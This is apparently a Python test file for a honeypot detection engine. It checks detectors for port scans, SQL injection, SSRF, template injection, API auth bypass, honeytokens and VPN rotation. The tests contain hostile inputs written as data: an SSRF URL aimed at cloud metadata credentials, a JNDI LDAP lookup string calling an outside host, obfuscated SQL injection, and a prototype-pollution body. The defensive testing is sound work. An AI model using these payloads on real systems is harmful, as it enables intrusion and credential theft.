import asyncio

from engine.analyzers.client_profiler import profile_client
from engine.analyzers.vpn_evasion import CrossIpCorrelator, analyze_vpn_and_proxy
from engine.collectors.request_collector import build_context
from engine.core.config import EngineConfig
from engine.core.detection import AttackCategory
from engine.core.engine import DetectionEngine
from engine.core.factory import build_default_engine
from engine.detectors.directory_enum import DirectoryEnumerationDetector
from engine.events.event import SecurityEvent
from engine.events.event_processor import EventProcessor
from engine.events.storage_interface import EventSink
from engine.network.connection_monitor import (
    HoneyPortSpec,
    _extract_protocol_details,
    _scrub_probe_bytes,
    extract_tls_sni,
)
from engine.network.port_scan_detector import PortScanDetector
from engine.rules.mitre import get_mitre_info, get_mitre_info_for_detector
from engine.server.request_handler import RequestHandler
from engine.server.response_simulator import ResponseSimulator


class _InMemorySink(EventSink):
    def __init__(self) -> None:
        self.events: list[SecurityEvent] = []

    async def save(self, event: SecurityEvent) -> None:
        self.events.append(event)


def test_request_handler_processes_probe_and_returns_http_response():
    sink = _InMemorySink()
    engine = DetectionEngine()
    engine.register_detector(DirectoryEnumerationDetector())
    handler = RequestHandler(engine, EventProcessor(sink))

    raw = b"GET /.env HTTP/1.1\r\nHost: localhost\r\n\r\n"
    response = asyncio.run(handler.handle(raw, "127.0.0.1"))

    assert response.startswith(b"HTTP/1.1 403 Forbidden")
    assert len(sink.events) == 1
    assert sink.events[0].attack_category == AttackCategory.DIRECTORY_ENUMERATION


def test_port_scan_detector_flags_distinct_ports():
    detector = PortScanDetector(EngineConfig(port_scan_distinct_ports=3, port_scan_window_seconds=30))

    assert detector.record_connection("10.0.0.9", 2222, now=1.0) is None
    assert detector.record_connection("10.0.0.9", 2121, now=2.0) is None
    res = detector.record_connection("10.0.0.9", 3307, now=3.0)

    assert res is not None
    assert res.category == AttackCategory.PORT_SCAN


def test_mitre_mapping_and_decoy_lures():
    mitre = get_mitre_info(AttackCategory.SQL_INJECTION)
    assert mitre["technique_id"] == "T1190"
    assert mitre["tactic"] == "Initial Access"

    sim = ResponseSimulator()
    robots = sim.build_response("GET", "/robots.txt")
    assert robots.status_code == 200
    assert b"hp_decoy_sid" not in robots.to_bytes()
    assert "/admin/" in robots.body

    users = sim.build_response("GET", "/api/v1/users")
    assert users.status_code == 200
    assert "HONEYTOKEN_DECOY" in users.body

    login = sim.build_response("GET", "/wp-login.php")
    assert login.status_code == 200
    assert b"Set-Cookie: hp_decoy_sid=" in login.to_bytes()


def test_client_profiler_extracts_safe_hacker_details_without_passwords():
    ctx = build_context(
        source_ip="127.0.0.1",
        method="POST",
        target="/login?q=%2527%20UnIoN/**/SeLeCt",
        headers={
            "user-agent": "sqlmap/1.8",
            "x-forwarded-for": "198.51.100.77",
        },
        body=b"username=admin_ops&password=supersecretpassword",
    )
    meta = profile_client(ctx, raw_target="/login?q=%2527%20UnIoN/**/SeLeCt", automation_score=0.8)
    assert meta["client_tool_hint"] == "sqlmap"
    assert meta["attempted_username"] == "admin_ops"
    assert "supersecretpassword" not in str(meta)
    assert "double_url_encoding" in meta["obfuscation_techniques"]
    assert "sql_comment_obfuscation" in meta["obfuscation_techniques"]
    assert "mixed_case_evasion" in meta["obfuscation_techniques"]
    assert "missing_host" in meta["header_anomalies"]
    assert "proxy_headers_present" in meta["header_anomalies"]
    assert len(meta["payload_sha256"]) == 16


def test_advanced_detectors_ssrf_ssti_api_and_honeytoken():
    eng = build_default_engine()
    assert len(eng.detectors) == 12

    ssrf_ctx = build_context(
        source_ip="127.0.0.1",
        method="GET",
        target="/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        headers={"host": "localhost", "user-agent": "curl/8.5"},
        body=b"",
    )
    ssrf_hits = eng.analyze(ssrf_ctx)
    assert any(r.detector == "ssrf_cloud_metadata" for r in ssrf_hits)
    assert get_mitre_info_for_detector("ssrf_cloud_metadata", AttackCategory.SUSPICIOUS_REQUEST)["technique_id"] == "T1552.005"

    ssti_ctx = build_context(
        source_ip="127.0.0.1",
        method="GET",
        target="/render?q=${jndi:ldap://198.51.100.1/a}&name={{7*7}}",
        headers={"host": "localhost", "user-agent": "tplmap/0.5"},
        body=b"",
    )
    assert any(r.detector == "ssti_template_injection" for r in eng.analyze(ssti_ctx))

    api_ctx = build_context(
        source_ip="127.0.0.1",
        method="POST",
        target="/api/users/update",
        headers={"host": "localhost", "user-agent": "python-requests/2.31", "x-original-url": "/admin"},
        body=b'{"__proto__":{"is_admin":true}}',
    )
    assert any(r.detector == "api_auth_bypass" for r in eng.analyze(api_ctx))

    canary_ctx = build_context(
        source_ip="127.0.0.1",
        method="POST",
        target="/api/status?canary=AKIA_DECOY_HONEYGRID_0000",
        headers={"host": "localhost", "user-agent": "curl/8.5"},
        body=b"probe_id=HONEYTOKEN_DECOY_0000_DO_NOT_USE",
    )
    assert any(r.detector == "honeytoken_canary" for r in eng.analyze(canary_ctx))


def test_decoy_canary_lures_and_tcp_probe_scrubbing():
    sim = ResponseSimulator()
    aws_resp = sim.build_response("GET", "/.aws/credentials")
    assert aws_resp.status_code == 200
    assert "AKIA_DECOY_HONEYGRID_0000" in aws_resp.body

    banner, preview, proto, _sni = _scrub_probe_bytes(b"USER admin\r\nPASS supersecretpass\r\n")
    assert proto == "tcp-payload"
    assert "USER admin" in banner
    assert "supersecretpass" not in preview
    assert "[CREDENTIAL_LINE_REDACTED]" in preview


def test_honeyport_tls_sni_and_protocol_extraction():
    host_b = b"vault.internal.local"
    sni_entry = b"\x00" + len(host_b).to_bytes(2, "big") + host_b
    sni_list = len(sni_entry).to_bytes(2, "big") + sni_entry
    ext = b"\x00\x00" + len(sni_list).to_bytes(2, "big") + sni_list
    exts = len(ext).to_bytes(2, "big") + ext
    body = b"\x03\x03" + (b"\x11" * 32) + b"\x00\x00\x02\x13\x01\x01\x00" + exts
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    hello = b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs

    assert extract_tls_sni(hello) == "vault.internal.local"
    b_txt, p_txt, proto, sni = _scrub_probe_bytes(hello)
    assert proto == "tls-handshake"
    assert sni == "vault.internal.local"
    assert "vault.internal.local" in b_txt

    u_telnet, cmds_telnet = _extract_protocol_details("telnet", b"root\r\nPASS secret123\r\n")
    assert u_telnet == "root"
    assert "LOGIN_PROMPT" in cmds_telnet

    u_redis, cmds_redis = _extract_protocol_details("redis", b"CONFIG GET *\r\nPING\r\n")
    assert u_redis == ""
    assert "CONFIG" in cmds_redis

    spec = HoneyPortSpec(port=6380, service_name="redis-decoy", protocol_preset="redis", tarpit_ms=100)
    assert spec.port == 6380


def test_vpn_evasion_cross_ip_rotation_and_private_leak():
    correlator = CrossIpCorrelator()
    hdrs1 = {
        "host": "localhost",
        "user-agent": "Mozilla/5.0 Firefox/120.0",
        "accept-language": "en-US",
        "via": "1.1 privoxy-exit",
        "x-forwarded-for": "192.168.1.44, 198.51.100.88",
        "cookie": "hp_decoy_sid=decoytrap999",
    }
    ctx1 = build_context(source_ip="198.51.100.10", method="GET", target="/", headers=hdrs1, body=b"")
    meta1 = analyze_vpn_and_proxy(
        ctx1,
        raw_headers=hdrs1,
        header_order=list(hdrs1.keys()),
        http_version="HTTP/1.1",
        client_tool_hint="browser-ua",
        correlator=correlator,
    )
    assert meta1["actor_fingerprint"].startswith("fp:")
    assert "192.168.1.44" in meta1["header_leaked_ips"]
    assert meta1["ip_rotation_detected"] is False

    # Same actor rotates to a second VPN exit IP while keeping fingerprint + trap cookie
    hdrs2 = {
        "host": "localhost",
        "user-agent": "Mozilla/5.0 Firefox/120.0",
        "accept-language": "en-US",
        "cookie": "hp_decoy_sid=decoytrap999",
    }
    ctx2 = build_context(source_ip="203.0.113.55", method="GET", target="/console", headers=hdrs2, body=b"")
    meta2 = analyze_vpn_and_proxy(
        ctx2,
        raw_headers=hdrs2,
        header_order=list(hdrs1.keys()),
        http_version="HTTP/1.1",
        client_tool_hint="browser-ua",
        correlator=correlator,
    )
    assert meta2["ip_rotation_detected"] is True
    assert meta2["vpn_proxy_likelihood"] == "HIGH"
    assert set(meta2["linked_ips"]) == {"198.51.100.10", "203.0.113.55"}
